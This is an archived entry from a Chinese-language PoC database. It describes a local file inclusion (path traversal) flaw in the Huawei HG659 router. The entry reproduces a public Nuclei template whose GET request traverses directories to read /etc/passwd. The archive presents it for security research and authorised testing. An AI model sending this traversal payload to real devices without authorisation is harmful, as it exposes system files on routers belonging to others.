---
title: 'huawei-hg659-lfi: HUAWEI HG659 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: Huawei HG659
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huawei-hg659-lfi.yaml
biupoc_url: https://poc.biu.life/ti/IiA1RN1voYdHWrmXFd4feleU8nfJTgpWnzHFdvkb4a56MCcF-rslRszd6zvVzOF6i0NyDcbeC8H9yCdYOaqUWabR08JUhopzLeF1tw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huawei-hg659-lfi.yaml
- https://x.com/pikpikcu/status/1406782172443287559
- https://s4e.io/tools/huawei-hg659-local-file-inclusion
- https://github.com/hktalent/MyDocs/blob/main/Huawei%20HG659%20lib%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# huawei-hg659-lfi: HUAWEI HG659 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IiA1RN1voYdHWrmXFd4feleU8nfJTgpWnzHFdvkb4a56MCcF-rslRszd6zvVzOF6i0NyDcbeC8H9yCdYOaqUWabR08JUhopzLeF1tw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei HG659
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HUAWEI HG659 is vulnerable to local file inclusion.

## PoC

```yaml
id: huawei-hg659-lfi

info:
  name: HUAWEI HG659 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: HUAWEI HG659 is vulnerable to local file inclusion.
  reference:
    - https://twitter.com/sec715/status/1406782172443287559
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,huawei,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/lib///....//....//....//....//....//....//....//....//etc//passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022052cc645d247985cf302b65fb529c596b76a8bb5695faee03f4c0607f770b15b5022100ceada2efd2eb98396154f4631be51cc44ac7ff2c435080b3c13c0a99260799a4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huawei-hg659-lfi-huawei-hg659-local-file-inclusion.yaml`](../../pocs/2025/2025_huawei-hg659-lfi-huawei-hg659-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huawei-hg659-lfi.yaml
- https://x.com/pikpikcu/status/1406782172443287559
- https://s4e.io/tools/huawei-hg659-local-file-inclusion
- https://github.com/hktalent/MyDocs/blob/main/Huawei%20HG659%20lib%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
